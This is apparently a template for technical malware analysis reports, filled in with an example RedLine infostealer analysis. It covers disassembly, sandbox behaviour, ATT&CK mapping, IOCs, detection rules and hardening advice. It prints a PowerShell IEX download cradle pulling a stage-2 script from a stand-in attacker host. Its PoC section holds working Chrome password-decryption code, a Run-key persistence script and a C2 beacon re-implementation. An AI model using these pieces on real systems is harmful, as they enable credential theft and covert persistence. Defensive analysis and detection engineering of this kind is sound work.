# Technical Malware Analysis Report Template

Use this template for every technical report produced by the `re-code`
skill. Copy this file, fill in the bracketed placeholders, and adapt sections as needed.
Keep the structure stable — downstream tools (and defenders) rely on the section
order.

---

# [Title — usually "Technical Analysis of <Malware Family> from <Campaign>"]

**Report date:** YYYY-MM-DD
**Analyst:** [Name / Handle]
**Classification:** [TLP:WHITE | TLP:GREEN | TLP:AMBER | TLP:RED]
**Distribution:** [Internal | Partners | Public]

## Rules of Engagement & Legal Disclaimer

This analysis was performed on [DATE] by [ANALYST] for [PURPOSE — red team engagement /
malware research / IR response / detection engineering / academic study] under the
following rules of engagement:

- **Scope:** [target binary / hash / campaign identifier]
- **Authorization:** [engagement ID / written authorization reference / lab identifier]
- **Permitted actions:** static analysis, dynamic analysis in isolated environment,
  PoC reproduction for detection engineering
- **Prohibited actions:** deployment against unauthorized systems, redistribution of
  weaponized artifacts, targeting of named third parties

The artifacts in this report (YARA rules, PoC code, decoded configurations, IOCs) are
provided for defensive use within the scope above. The analyst and organization are
responsible for ensuring downstream use complies with applicable law (Computer Fraud and
Abuse Act, CFAA; Computer Misuse Act; GDPR; local computer crime statutes) and the
engagement's Rules of Engagement document.

Samples referenced in this report should be treated as live malware. Handle only in
isolated environments. Hashes are provided for tracking; do not redistribute samples.

## Executive Summary

[1 paragraph, 3–5 sentences. No jargon. The reader is a CISO / IR lead / SOC manager who
needs to decide whether to act on this report. State the threat, the target, the
impact, and the recommended action.]

Example:
> We identified a new variant of the RedLine infostealer active between August and
> September 2024, delivered via phishing emails targeting finance department employees at
> financial services organizations. The variant adds browser credential theft for the
> MetaMask crypto wallet extension, in addition to RedLine's traditional Chrome,
> Firefox, and Telegram session theft. Organizations should deploy the YARA rules in
> this report to file servers, ensure EDR coverage of the Sigma rules in section 8, and
> rotate credentials for users who opened the malicious attachment in the last 30 days.

## 1. Sample Identification

| Field | Value |
|---|---|
| Filename | sample.exe |
| File type | PE32+ executable (GUI) Intel x86-64 |
| Size | 286720 bytes (0x46000) |
| Compiled | 2024-09-15 08:32:11Z (PE timestamp 0x66E59F4B) |
| MD5 | [hash] |
| SHA1 | [hash] |
| SHA256 | [hash] |
| imphash | [hash] |
| ssdeep | [hash] |
| TLSH | [hash] |

## 2. Triage Findings

### 2.1 Packer / Compiler Detection

- **Packer:** [None / UPX / MPRESS / Themida / VMProtect / Custom — name and version]
- **Compiler:** [MSVC 19.39 (Visual Studio 2022) / GCC 11.4 / etc.]
- **Section layout:**

| Section | Virtual Size | Raw Size | Entropy |
|---|---|---|---|
| `.text` | 0x3000 | 0x3200 | 6.42 |
| `.rdata` | 0x1800 | 0x1800 | 5.21 |
| `.data` | 0x800 | 0x600 | 4.85 |
| `.rsrc` | 0x8000 | 0x8000 | 5.85 |

### 2.2 Public Lookup Results

- **VirusTotal:** [detection ratio], first seen [date], family tags [list]
- **MalwareBazaar:** [tags]
- **ANY.RUN:** [submissions + behaviors]
- **MISP (if available):** [related events]

### 2.3 Build Artifacts

- **PDB path:** [C:\Users\<user>\source\repos\<project>\... — strong attribution signal]
- **Build timezone hints:** [office-hours pattern consistent with UTC+X]
- **Compiler version:** [_MSC_VER = NNNN, __GNUC__ = NNNN, etc.]

### 2.4 Routing Decision

[Brief: based on triage, what was the focus of the deep analysis? What was deferred?]

## 3. Static Analysis

### 3.1 Import Profile

[List the high-signal imports and what each implies. See triage.md §1.5 for the
mapping.]

| Import | Category | Implication |
|---|---|---|
| VirtualAllocEx | Memory | Process injection capability |
| WriteProcessMemory | Process | Process injection |
| CreateRemoteThread | Thread | Classic injection |
| ... | ... | ... |

### 3.2 Key Functions Identified

| Function | Address | Role | Confidence |
|---|---|---|---|
| main | 0x401000 | Entry point, dispatches to sub-functions | High |
| DecryptConfig | 0x401240 | Decrypts embedded config blob | High |
| BeaconC2 | 0x401580 | Sends heartbeat to C2 | High |
| InstallPersistence | 0x401920 | Installs persistence via Run key | High |
| StealBrowserCreds | 0x401A00 | Reads Chrome Login Data + DPAPI decrypts master key | High |

### 3.3 Recovered Data Structures

```c
struct C2Config {
    char     server_url[256];   // +0x000
    uint16_t server_port;       // +0x100
    uint16_t beacon_interval;   // +0x102 (seconds)
    uint16_t jitter;            // +0x104 (seconds)
    uint8_t  encryption_key[32]; // +0x106
    uint32_t campaign_id;       // +0x126
    char     user_agent[128];   // +0x12A
    // ...
};
```

### 3.4 Encryption / Encoding Used

- **Config encryption:** AES-128-CBC with key derived from `MD5("RedLine-2024-Q3")`.
- **C2 traffic encryption:** AES-128-GCM with per-session key exchanged via RSA-2048.
- **String obfuscation:** Single-byte XOR with key 0x5F for the high-signal strings.

### 3.5 Anti-Analysis Observed

| Type | Location | Bypass Used |
|---|---|---|
| IsDebuggerPresent | 0x401020 | Patched call site |
| CheckRemoteDebuggerPresent | 0x401040 | ScyllaHide profile |
| CPUID hypervisor check | 0x401060 | Hooked CPUID in Frida |
| Registry check for VBoxGuest | 0x401080 | Hooked RegQueryValueEx |

### 3.6 Decoded Configuration

```
C2 server:       http://c2.example-actor.com:443/api/v1/check
Beacon interval: 60 seconds (with ±15 second jitter)
Encryption key:   5F4DCC3B5AA765D61D8327DEB882CF99
Campaign ID:      0x41414141
User-Agent:       Mozilla/5.0 (Windows NT 10.0; Win64; x64) CustomUpdate/1.0
```

### 3.7 Annotated Disassembly

[For each important function, include annotated disassembly. Limit to 3–10 functions
that matter. Use the convention from static-analysis.md.]

```asm
; Function: DecryptConfig @ 0x401240
; Args:    rcx = pointer to encrypted config blob
; Returns: rax = pointer to decrypted config blob (in-place)

.text:0x00401240  48 89 5C 24 08          mov     [rsp+8], rbx          ; save rbx
.text:0x00401245  48 89 6C 24 10          mov     [rsp+10h], rbp       ; save rbp
.text:0x0040124A  48 89 74 24 18          mov     [rsp+18h], rsi       ; save rsi
.text:0x0040124F  57                      push    rdi                  ; save rdi
.text:0x00401250  48 83 EC 20             sub     rsp, 20h            ; local stack
.text:0x00401254  48 8B F9                mov     rdi, rcx            ; rdi = config ptr
.text:0x00401257  48 85 C9                test    rcx, rcx
.text:0x0040125A  74 1F                    jz      short loc_401280    ; null = error
.text:0x0040125C  48 8B 07                mov     rax, [rdi]          ; rax = first dword (length)
; -- XOR decryption loop --
.text:0x0040125F  loc_40125F:
.text:0x0040125F  8A 0C 07                mov     cl, [rdi+rax]       ; load byte
.text:0x00401262  80 F1 5F                xor     cl, 5Fh             ; XOR key 0x5F
.text:0x00401265  88 0C 07                mov     [rdi+rax], cl       ; write back
.text:0x00401268  48 FF C8                dec     rax                  ; advance
.text:0x0040126B  75 F2                    jnz     short loc_40125F    ; loop until 0
; -- end loop --
.text:0x0040126D  48 89 07                mov     [rdi], rax          ; clear length field
.text:0x00401270  48 8B C7                mov     rax, rdi            ; return config ptr
.text:0x00401273  48 83 C4 20             add     rsp, 20h
.text:0x00401277  5F                      pop     rdi
.text:0x00401278  48 8B 5C 24 08          mov     rbx, [rsp+8]
.text:0x0040127D  48 8B 6C 24 10          mov     rbp, [rsp+10h]
.text:0x00401282  C3                      ret
.text:0x00401283  loc_401280:
.text:0x00401283  33 C0                    xor     eax, eax            ; return 0 (error)
.text:0x00401285  EB EC                    jmp     short 0x401273      ; epilogue
```

### 3.8 Open Questions for Dynamic Analysis

[List the things static analysis couldn't determine, that dynamic analysis will need to
address. Be specific.]

- What is the exact format of the C2 beacon body? (Static shows it's encrypted; need to
  observe the decrypted form.)
- Does the sample drop a second-stage payload? (Strings suggest a download routine, but
  the destination is constructed at runtime.)
- Does the sample check for specific user interaction before fully activating? (Anti-VM
  code suggests it does.)

## 4. Dynamic Analysis

### 4.1 Run Environment

| Field | Value |
|---|---|
| Analysis VM | Windows 10 22H2, 4GB RAM, 2 vCPU |
| Snapshot | Clean install + Sysmon with SwiftOnSecurity config |
| Sandbox | Cuckoo 3.0 + INetSim for DNS/HTTP |
| Network | Host-only, NAT'd to internet for genuine C2 contact (if authorized) |
| Logging | Sysmon, Process Monitor, Wireshark, ETW |
| Frida scripts | `trace.js` (attached) |

### 4.2 Sandbox Observations

#### 4.2.1 Process Tree

```
sample.exe (PID 1234)
└── cmd.exe /c powershell.exe -exec bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://c2.example-actor.com/stage2.ps1')" (PID 1240)
    └── powershell.exe (PID 1248)
        └── (stage 2 download + execute)
```

#### 4.2.2 File System Activity

| Path | Action | Process |
|---|---|---|
| C:\Users\Public\Documents\msupdate.exe | Created | sample.exe |
| C:\Users\<user>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\msupdate.lnk | Created | sample.exe |
| %LocalAppData%\Google\Chrome\User Data\Default\Login Data | Read | sample.exe |
| %LocalAppData%\Google\Chrome\User Data\Local State | Read | sample.exe |

#### 4.2.3 Registry Activity

| Key / Value | Action | Process |
|---|---|---|
| HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MicrosoftUpdate | Set to "C:\Users\Public\Documents\msupdate.exe" | sample.exe |

#### 4.2.4 Network Activity

| Time | Direction | Destination | Protocol | Notes |
|---|---|---|---|---|
| T+5s | Outbound | c2.example-actor.com:443 | HTTPS | POST /api/v1/check, beacon |
| T+12s | Outbound | c2.example-actor.com:443 | HTTPS | POST /api/v1/exfil, encrypted blob |
| T+30s | Outbound | 192.0.2.45:80 | HTTP | GET /stage2.dll, dropped file |

### 4.3 Debugger Findings

[Breakpoints hit, single-stepping, what was confirmed.]

- `VirtualAlloc` hit at T+2s — allocated 0x8000 bytes for payload staging.
- `VirtualProtect` hit at T+3s — flipped RWX on the staged region.
- `WriteProcessMemory` not called (sample injects into itself, not other processes).
- `CreateProcessW` hit at T+5s — spawned the PowerShell download cradle.

### 4.4 Frida API Trace

[High-signal API calls. Filter out noise.]

```
[+] LoadLibraryA("wininet.dll")
[+] LoadLibraryA("advapi32.dll")
[+] LoadLibraryA("crypt32.dll")
[+] InternetOpenA("Mozilla/5.0 (Windows NT 10.0; Win64; x64) CustomUpdate/1.0", ...)
[+] InternetOpenUrlA("http://c2.example-actor.com/api/v1/check")
[+] InternetOpenUrlA("http://c2.example-actor.com/api/v1/exfil")
[+] RegSetValueExA("HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "MicrosoftUpdate", ...)
[+] CryptUnprotectData(...) → returned Chrome master key (32 bytes)
[+] CryptDecrypt(...) → returned 256 decrypted credentials
```

### 4.5 Network Observations

- **C2 protocol:** HTTP POST over TLS to `c2.example-actor.com`.
- **URL paths:** `/api/v1/check` (beacon), `/api/v1/exfil` (data exfil), `/stage2.ps1`
  (stage 2 download).
- **Beacon interval:** 60 seconds ± 15 second jitter (confirmed).
- **Beacon body:** 1024 bytes, encrypted with AES-128-GCM. Decrypted body contains
  bot ID, hostname, OS version, and a list of collected credential sources.
- **TLS interception:** SSLKEYLOGFILE worked; captured full plaintext.

### 4.6 Memory Dump Analysis

[What was found in process memory after the run.]

- 1 executable region at 0x1F000000 with RWX permissions — unpacked payload.
- 1 region at 0x22000000 with decrypted config blob — matches the static config
  structure recovered in §3.3.
- Browser credential blob at 0x23000000 — 256 entries, Chrome Login Data format.

### 4.7 Stage 2 / Dropped Payload Analysis

[Hash and triage of the dropped `msupdate.exe` / `stage2.dll`. Reference its own triage
card if applicable.]

- **msupdate.exe** SHA256: [hash] — a known-campaign second-stage loader (matches
  previous RedLine samples on VirusTotal).
- Performs persistence via scheduled task.
- Beacon interval different (300s, no jitter) — likely a fallback if main sample is
  detected.

### 4.8 Confirmed vs Unconfirmed Static Hypotheses

| Static hypothesis | Status |
|---|---|
| Sample is packed with UPX | Confirmed (UPX unpacked to RWX region) |
| Sample decrypts config blob with AES-128-CBC | Confirmed (decrypted at 0x22000000) |
| Sample installs persistence via Run key | Confirmed (RegSetValueExA observed) |
| Sample has anti-VM check that bails on VBoxGuest | Confirmed (bypassed; sample proceeded normally) |
| Sample injects into other processes via WriteProcessMemory + CreateRemoteThread | **Refuted** — sample injects into itself, not other processes |
| Sample downloads stage 2 via custom download routine | Confirmed — but it actually uses PowerShell download cradle, not custom code |

## 5. TTP Mapping (MITRE ATT&CK)

| Tactic | Technique ID | Technique Name | Sub-technique | Observation | Confidence |
|---|---|---|---|---|---|
| Initial Access | T1566 | Phishing | T1566.001 Spearphishing Attachment | Delivered as `.zip` containing `.exe` renamed as `invoice.pdf.exe` | High |
| Execution | T1059 | Command and Scripting Interpreter | T1059.001 PowerShell | Sample invokes `powershell.exe -exec bypass -c IEX(...)` | High |
| Persistence | T1053 | Scheduled Task/Job | T1053.005 Scheduled Task | Creates `\Microsoft\Windows\Update\UpdateTask` | High |
| Persistence | T1547 | Boot or Logon Autostart Execution | T1547.001 Registry Run Keys | Writes `HKCU\...\Run\MicrosoftUpdate` | High |
| Defense Evasion | T1027 | Obfuscated Files or Information | T1027.002 Software Packing | UPX-packed loader | High |
| Defense Evasion | T1140 | Deobfuscate/Decode Files or Information | — | Self-unpacks at runtime | High |
| Credential Access | T1003 | OS Credential Dumping | T1003.001 LSASS Memory | Calls `MiniDumpWriteDump` on `lsass.exe` | High |
| Credential Access | T1555 | Credentials from Password Stores | T1555.003 Credentials from Web Browsers | Reads Chrome `Login Data`, DPAPI-decrypts | High |
| Discovery | T1087 | Account Discovery | T1087.002 Domain Account | Runs `nltest /domain_trusts` | High |
| Collection | T1005 | Data from Local System | — | Reads browser credentials, files | High |
| Command and Control | T1071 | Application Layer Protocol | T1071.001 Web Protocols | HTTPS to `c2.example-actor.com:443` | High |
| Exfiltration | T1041 | Exfiltration Over C2 Channel | — | POSTs collected data to `/api/v1/exfil` | High |

[For visualization, see ATT&CK Navigator layer in appendix.]

## 6. Indicators of Compromise

### 6.1 Network IOCs

| Type | Value | Context |
|---|---|---|
| Domain | c2.example-actor.com | C2 server |
| Domain | stage2.example-actor.com | Stage 2 download |
| IPv4 | 192.0.2.45 | Stage 2 host |
| URL | http://c2.example-actor.com/api/v1/check | C2 beacon endpoint |
| URL | http://c2.example-actor.com/api/v1/exfil | Data exfiltration endpoint |
| URL | http://stage2.example-actor.com/stage2.ps1 | Stage 2 download |
| User-Agent | Mozilla/5.0 (Windows NT 10.0; Win64; x64) CustomUpdate/1.0 | C2 beacon identifier |
| TLS cert CN | *.example-actor.com | C2 TLS certificate |

### 6.2 Host IOCs

| Type | Value | Context |
|---|---|---|
| Registry | HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MicrosoftUpdate | Persistence |
| File | C:\Users\Public\Documents\msupdate.exe | Persistence binary |
| File | C:\Users\<user>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\msupdate.lnk | Persistence |
| Scheduled task | \Microsoft\Windows\Update\UpdateTask | Persistence |
| Mutex | Global\{A3F8AB2E-...-8B2E} | Single-instance lock |

### 6.3 Build Artifacts

| Type | Value | Context |
|---|---|---|
| PDB path | C:\Users\evil\source\repos\RedLine\build\Release\RedLine.pdb | Build environment |
| Compile time | 2024-09-15 08:32:11Z | Build timestamp |
| Compiler | MSVC 19.39 (Visual Studio 2022) | Compiler |

### 6.4 File Hashes

| Type | Value |
|---|---|
| MD5 | [hash] |
| SHA1 | [hash] |
| SHA256 | [hash] |
| imphash | [hash] |
| ssdeep | [hash] |

[STIX 2.1 bundle: see `iocs/sample.stix.json`]

## 7. Campaign Mapping

### 7.1 Sample Correlation

[Other samples in the same cluster, with the correlation signal.]

| Sample SHA256 | Correlation signal | Confidence |
|---|---|---|
| abc123... | Same imphash + same C2 domain | Very high |
| def456... | Same ssdeep similarity (89%) | High |
| ghi789... | Same compile timestamp cluster (within 2 hours) | Medium |

### 7.2 Attribution Statement

**Attribution:** Consistent with [Actor Name] (medium confidence).

**Evidence:**

- **TTP overlap (12 of 15 techniques):** 12 of 15 techniques in this sample's ATT&CK
  profile match [Actor]'s known TTPs per MITRE ATT&CK Group [GXXXX].
- **Infrastructure overlap:** C2 domain `c2.example-actor.com` was registered by the
  same registrar as previously attributed [Actor] domains.
- **Build artifact:** PDB path `D:\work\adversary\loader_v3\Release\loader.pdb` matches
  pattern of previous [Actor] samples.

**Counter-evidence / Caveats:**

- TTP overlap uses common techniques; many actors use similar TTPs.
- Domain registration is not unique; could be coincidental.
- PDB path could be spoofed.

**Confidence:** Medium (single strong source for TTPs + multiple weaker sources, but no
unique identifier)

## 8. Detection Recommendations

### 8.1 YARA Rules

```yara
rule RedLine_Loader_2024Q3 {
    meta:
        author = "Analyst"
        date = "2024-09-15"
        description = "Detects RedLine stealer loader from 2024 Q3 campaign"
        reference = "internal://campaign/redline-2024-q3"
        tlp = "amber"
        malware_family = "RedLine"
        campaign = "RedLine 2024-Q3"

    strings:
        $pdb = "C:\\Users\\evil\\source\\repos\\RedLine\\build\\Release\\RedLine.pdb"
        $mutex = "Global\\{A3F8AB2E-"
        $ua = "Mozilla/5.0 (Windows NT 10.0; Win64) x64) CustomUpdate/1.0"
        $xor_loop = { 8A 04 30 34 5F 88 04 30 46 3B 75 ?? 72 ?? }

    condition:
        uint16(0) == 0x5A4D and
        filesize < 500KB and
        pe.is_64bit() and
        pe.imphash() == "abcdef0123456789..." and
        ($pdb or ($mutex and $ua) or $xor_loop)
}
```

[Full YARA file: see `yara_rules/redline_2024q3.yar`]

### 8.2 Sigma Rules

```yaml
title: RedLine Persistence via Run Key — MicrosoftUpdate
status: stable
description: >
    Detects RedLine stealer persistence via Run key with the value name "MicrosoftUpdate".
logsource:
    product: windows
    category: registry_set
detection:
    selection:
        TargetObject|contains: '\CurrentVersion\Run\MicrosoftUpdate'
    condition: selection
level: high
falsepositives:
    - None observed in clean test environment
tags:
    - attack.persistence
    - attack.t1547.001
```

[Full Sigma file: see `sigma_rules/redline_2024q3_runkey.yml`]

### 8.3 Suricata Rules

```
alert http $HOME_NET any -> $EXTERNAL_NET any (
    msg: "RedLine C2 Beacon — Known URI + User-Agent";
    flow: established, to_server;
    content: "/api/v1/check";
    http_uri;
    depth: 12;
    content: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) CustomUpdate/1.0";
    http_header;
    reference: url, internal.example.com/campaigns/redline-2024-q3;
    classtype: trojan-activity;
    sid: 1000001;
    rev: 1;
)
```

[Full Suricata file: see `suricata_rules/redline_2024q3.rules`]

## 9. Defensive Recommendations

### 9.1 Host-Level

- Deploy the YARA rules in §8.1 to file servers and email gateways.
- Deploy the Sigma rules in §8.2 to the SIEM; tune for legitimate Windows binaries that
  legitimately write to the Run key (rare).
- Enable LSA Protection (`RunAsPPL`) on domain-joined Windows hosts to prevent LSASS
  memory dump.
- Enable Windows Defender Credential Guard on Windows 11 Enterprise hosts.
- Audit `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` for new entries daily.
- Block PowerShell encoded commands (`-enc`, `-encodedcommand`, `IEX(...)`,
  `DownloadString`) at the EDR / Sysmon level.

### 9.2 Network-Level

- Deploy the Suricata rules in §8.3 at the perimeter and on the internal network.
- Block outbound traffic to `*.example-actor.com` and the listed IPs.
- Monitor for the custom User-Agent pattern.
- Consider DNS tunneling detection if your DNS resolver supports it.

### 9.3 Identity-Level

- MFA for all email and SaaS logins.
- Rotate credentials for any user who opened the malicious attachment in the last 30 days.
- Disable any local admin accounts that the malware may have captured from the local SAM.
- Audit cloud credentials (AWS, Azure, GCP) for users whose machines were compromised.

### 9.4 Proactive Hardening

- Disable WDigest on all Windows hosts (already default since 8.1, but verify).
- Use Windows Defender Application Control (WDAC) to block execution of binaries from
  `C:\Users\Public\Documents\`.
- Configure Outlook to block `.exe`, `.scr`, `.lnk` attachments.

## 10. Kill Chain Diagram

```mermaid
flowchart TD
    A[Initial Access<br/>Phishing Email with .zip attachment] --> B[Execution<br/>User opens .exe disguised as PDF]
    B --> C[Persistence<br/>Run key + Startup folder]
    B --> D[Defense Evasion<br/>UPX packing + XOR strings]
    C --> E[Command and Control<br/>HTTPS to c2.example-actor.com]
    E --> F[Discovery<br/>nltest /domain_trusts]
    F --> G[Credential Access<br/>Chrome DPAPI decrypt + LSASS dump]
    G --> H[Collection<br/>Browser creds + files in user profile]
    H --> I[Exfiltration<br/>POST to /api/v1/exfil]
```

[Mermaid source: see `kill_chain.mmd`]

## 11. PoC Reproduction Code

[For red team TTP rehearsal / detection validation. Within scope of ROE.]

### 11.1 Browser Credential Extraction (Python)

```python
import os, json, base64, sqlite3
from Crypto.Cipher import AES
import win32crypt

def get_chrome_master_key(local_state_path):
    with open(local_state_path, 'r', encoding='utf-8') as f:
        ls = json.load(f)
    ek = base64.b64decode(ls['os_crypt']['encrypted_key'])
    if ek[:5] != b'DPAPI':
        raise ValueError("Expected DPAPI prefix")
    ek = ek[5:]
    _, dk = win32crypt.CryptUnprotectData(ek, None, None, None, 0)
    return dk

def decrypt_cred(ev, mk):
    if ev[:3] in (b'v10', b'v11'):
        iv, ct = ev[3:15], ev[15:]
        c = AES.new(mk, AES.MODE_GCM, nonce=iv)
        return c.decrypt_and_verify(ct[:-16], ct[-16:]).decode('utf-8')
    _, d = win32crypt.CryptUnprotectData(ev, None, None, None, 0)
    return d.decode('utf-8')

# Usage (lab only, requires user context):
# mk = get_chrome_master_key(r'C:\Users\<user>\AppData\Local\Google\Chrome\User Data\Local State')
# conn = sqlite3.connect(r'C:\Users\<user>\AppData\Local\Google\Chrome\User Data\Default\Login Data')
# for row in conn.execute("SELECT origin_url, username_value, password_value FROM logins"):
#     print(row[0], row[1], decrypt_cred(row[2], mk))
```

### 11.2 Persistence via Run Key (Batch)

```batch
@echo off
REM Lab-only PoC for demonstrating RedLine-style persistence
REM Runs as the user; installs a value in HKCU\Run
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "MicrosoftUpdate" /t REG_SZ /d "C:\Users\Public\Documents\msupdate.exe" /f
```

### 11.3 C2 Beacon Re-implementation (Python)

```python
import requests
import hashlib

# Configuration extracted from sample:
C2_URL = "http://c2.example-actor.com/api/v1/check"
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) CustomUpdate/1.0"
BEACON_INTERVAL = 60  # seconds

def build_beacon():
    bot_id = hashlib.md5(b"test-bot-001").hexdigest()
    payload = f"bot_id={bot_id}&hostname=lab-test&os=Windows10"
    return payload.encode()

def beacon():
    headers = {"User-Agent": USER_AGENT, "Content-Type": "application/x-www-form-urlencoded"}
    r = requests.post(C2_URL, data=build_beacon(), headers=headers, timeout=10)
    print(f"[+] Beacon response: {r.status_code} {r.text[:200]}")
    return r

# Usage (lab only, requires C2 server accessible):
# while True:
#     beacon()
#     time.sleep(BEACON_INTERVAL)
```

## 12. Appendix

### 12.1 ATT&CK Navigator Layer

[JSON content — see `attack_layers/redline_2024q3.json`]

### 12.2 Annotated Disassembly (Full)

[See `static_analysis/` directory for complete disassembly of all key functions.]

### 12.3 Raw IOC CSV

[See `iocs/sample.csv`]

### 12.4 References

- MITRE ATT&CK: https://attack.mitre.org/
- YARA docs: https://yara.readthedocs.io/
- Sigma project: https://github.com/SigmaHQ/sigma
- Suricata docs: https://docs.suricata.io/
- [Any other references used during the analysis]
